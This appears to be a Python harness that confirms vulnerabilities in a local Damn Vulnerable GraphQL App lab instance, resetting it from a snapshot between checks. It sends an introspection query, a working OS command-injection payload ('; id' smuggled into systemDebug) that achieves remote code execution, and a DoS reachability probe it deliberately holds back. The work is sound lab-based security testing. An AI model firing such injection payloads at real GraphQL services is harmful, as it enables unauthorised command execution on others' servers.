#!/usr/bin/env python3
"""
dvga_confirm.py -- confirm DVGA (Damn Vulnerable GraphQL App) vulns under sinkconfirm's evidence
contract, with vlab's golden-snapshot reset between candidates. vlab target #3.

New surface vs VAmPI/Juice Shop: a GraphQL endpoint (POST /graphql). Demonstrates the harness
reasoning over a different protocol, and a new confirmed class (OS command injection / RCE).

Reset (no systemd): stop the gevent server on :5013 -> restore the golden clean dvga.db ->
restart `python app.py` (venv-first PATH so DVGA's internal `python3 setup.py` seed-once resolves
the venv interpreter) -> health-check. Mirrors vlab/environments/dvga/reset.sh semantics.
"""
from __future__ import annotations
import json, os, re, subprocess, sys, time, urllib.request, urllib.error

sys.path.insert(0, os.environ.get("SINKCONFIRM_PKG", os.path.join(os.path.dirname(__file__), "..", "sinkconfirm")))
from sinkconfirm.result import ConfirmResult, Evidence, EvidenceStrength  # noqa: E402

RT = os.environ.get("DVGA_RT", "/home/claude/vlab/runtime/dvga")
GOLDEN = os.environ.get("DVGA_GOLDEN", "/home/claude/vlab/runtime/dvga-golden.db")
LIVE_DB = f"{RT}/dvga.db"
LOG = os.environ.get("DVGA_LOG", "/home/claude/vlab/runtime/dvga.log")
PORT = 5013
BASE = f"http://127.0.0.1:{PORT}"
GQL = BASE + "/graphql"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


class Cand:
    def __init__(self, cid, label, at, kind="graphql_vuln", readiness="high"):
        self.id = cid; self.sink_label = label; self.sink_at = at
        self.evidence_kind = kind; self.readiness = readiness


def gql(query, timeout=15):
    body = json.dumps({"query": query}).encode()
    r = urllib.request.Request(GQL, data=body, headers={"Content-Type": "application/json"}, method="POST")
    try:
        x = OPENER.open(r, timeout=timeout)
        return x.status, json.loads(x.read().decode())
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read().decode())
        except Exception: return e.code, None
    except Exception:
        return 0, None


def _get(path):
    try:
        x = OPENER.open(urllib.request.Request(BASE + path, method="GET"), timeout=10)
        return x.status, x.read().decode()
    except Exception:
        return 0, ""


def _listeners(port=PORT):
    for cmd in (["lsof", f"-i:{port}", "-sTCP:LISTEN", "-t"], ["fuser", f"{port}/tcp"]):
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=5).stdout
            pids = re.findall(r"\d+", out)
            if pids: return pids
        except Exception:
            pass
    return []


def reset(timeout=30):
    t0 = time.time()
    for pid in _listeners():
        try: os.kill(int(pid), 9)
        except Exception: pass
    time.sleep(1)
    import shutil; shutil.copy2(GOLDEN, LIVE_DB)
    env = dict(os.environ, WEB_HOST="127.0.0.1", WEB_PORT=str(PORT),
               PATH=f"{RT}/.venv/bin:" + os.environ.get("PATH", ""))
    subprocess.Popen([f"{RT}/.venv/bin/python", "app.py"], cwd=RT, env=env,
                     stdout=open(LOG, "a"), stderr=subprocess.STDOUT, start_new_session=True)
    deadline = time.time() + timeout
    while time.time() < deadline:
        st, body = _get("/")
        if st == 200 and "Damn Vulnerable GraphQL" in body:
            return {"ok": True, "elapsed_s": round(time.time() - t0, 1)}
        time.sleep(1)
    return {"ok": False, "elapsed_s": round(time.time() - t0, 1)}


# ---- confirmations -----------------------------------------------------------
def c_introspection():
    cand = Cand("DVGA_introspection", "GraphQL introspection enabled", "core/app.py (introspection on)",
                kind="info_disclosure")
    st, d = gql("{__schema{types{name}}}")
    types = (d or {}).get("data", {}).get("__schema", {}).get("types", []) if isinstance(d, dict) else []
    if types:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "graphql_introspection_enabled", "endpoint": "POST /graphql",
                 "query": "{__schema{types{name}}}",
                 "observed": {"http_status": st, "types_disclosed": len(types),
                              "sample": [t["name"] for t in types[:6]]},
                 "non_destructive": "a single introspection query; reads schema, changes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "introspection_schema_dump",
                      f"POST /graphql introspection returned the full schema ({len(types)} types) to an "
                      "unauthenticated client; introspection should be disabled in production.", {"status": st})],
            strategy="dvga/introspection",
            notes="DVGA exposes GraphQL introspection -> schema/attack-surface disclosure.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"introspection query returned no types (HTTP {st}); may be disabled in this build. NOT safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="dvga/introspection")


def c_command_injection():
    cand = Cand("DVGA_cmd_injection", "systemDebug(arg) -> os.popen('ps '+arg)",
                "core/views.py:352", kind="os_command_injection")
    base_st, base = gql('{ systemDebug(arg:"aux") }')
    st, d = gql('{ systemDebug(arg:"; id") }')
    out = (d or {}).get("data", {}).get("systemDebug", "") if isinstance(d, dict) else ""
    m = re.search(r"uid=\d+\([^)]+\)", out or "")
    if m:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "os_command_injection_rce", "endpoint": "POST /graphql",
                 "query": '{ systemDebug(arg:"; id") }',
                 "observed": {"http_status": st, "id_output": m.group(0)},
                 "non_destructive": "injected a benign `id` after `ps`; no state changed"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "command_execution",
                      f"systemDebug(arg) builds `ps {{arg}}` and runs it via os.popen; arg='; id' executed the "
                      f"injected command, returning {m.group(0)!r}. OS command injection -> RCE.", {"status": st})],
            strategy="dvga/command_injection",
            notes="DVGA systemDebug resolver concatenates arg into a shell command -> RCE. Server-tier.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove systemDebug(arg:'; id') but did not observe `id` output (HTTP {st}). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="dvga/command_injection")


def c_dos_batching_hold():
    """GraphQL query batching + deeply-nested recursive queries are DVGA's DoS/brute-force surface.
    Confirming is a resource-exhaustion / brute-force outage -> authorized-isolated only; held
    STRONG_STATIC 'reachable, not detonated', consistent with the harness DoS policy."""
    cand = Cand("DVGA_dos_batching", "GraphQL query batching / deep recursion (no depth/cost limit)",
                "core/middleware.py (no depth/cost limit)", kind="dos")
    # non-destructive reachability check: a 2-deep nested query is accepted (the shape exists)
    st, d = gql("{ pastes(limit:1){ owner{ pastes{ id } } } }")
    reachable = isinstance(d, dict) and "data" in d
    return ConfirmResult.inconclusive(
        cand, blocker="GraphQL has no query depth/cost limit and permits batching; deeply-nested recursive "
        "queries and large batches are a denial-of-service / brute-force amplifier. Confirming is a deliberate "
        "resource-exhaustion outage, authorized only against an isolated instance -- not detonated here. "
        f"Reachability of nested queries observed (HTTP {st}). Explicitly NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="dvga/dos/hold",
        evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "no_depth_or_cost_limit",
                  f"nested recursive query accepted (reachable={reachable}); no depth/cost cap or batch limit "
                  "-> DoS/brute-force amplifier. Cataloged, not detonated.", {"status": st})])


CANDIDATES = [c_introspection, c_command_injection, c_dos_batching_hold]


def main():
    out = []
    print(f"NOTE: DVGA target {GQL}; reset = vlab golden-snapshot restore (no systemd)", file=sys.stderr)
    for fn in CANDIDATES:
        info = reset()
        r = fn()
        r.provenance = {"target": "dvga", "reset": info, "reset_model": "vlab golden-snapshot (stop/restore/start)"}
        r.validate()
        out.append(r)
        print(f"  [reset ok={info['ok']} {info['elapsed_s']}s] [{r.verdict.value:12}] "
              f"{r.headline_strength.value:13} {r.candidate_id:22} <- {r.strategy}", file=sys.stderr)
    outp = os.environ.get("DVGA_OUT", "/home/claude/vlab/runtime/dvga_results.jsonl")
    with open(outp, "w") as fh:
        for r in out:
            fh.write(json.dumps(r.to_dict()) + "\n")
    import collections
    print("\n=== DVGA SUMMARY ===", dict(collections.Counter(r.verdict.value for r in out)), file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
